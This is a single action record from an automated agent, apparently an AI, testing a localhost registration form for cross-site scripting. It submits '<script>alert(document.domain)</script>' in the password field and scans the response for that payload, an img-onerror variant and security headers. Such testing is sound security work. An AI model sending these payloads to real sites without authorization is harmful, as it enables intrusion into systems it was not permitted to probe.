# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 跟随重定向到step2检查password字段script payload回显","directly_call_identifier":"reg_xss_post_pass_script_follow_redirect","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: csrftoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg","keyword":"\u003cscript\u003e","method":"POST","post-params":"csrfmiddlewaretoken=aqL1h64Wk20xJgU5dWl8M7cVmR0Bhpcg\u0026name=testuser\u0026password=\u003cscript\u003ealert(document.domain)\u003c/script\u003e","redirect-times":3,"regexp-match":"\u003cscript\u003ealert\\(document\\.domain\\)\u003c/script\u003e|\u003cimg src=x onerror=alert\\(1\\)\u003e|Content-Security-Policy|X-XSS-Protection","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32790/accounts/register/step1/"},"next_movements":[{"id":"reg_xss_post_name_img","op":"done"},{"id":"reg_xss_post_pass_script","op":"doing"}]}
```

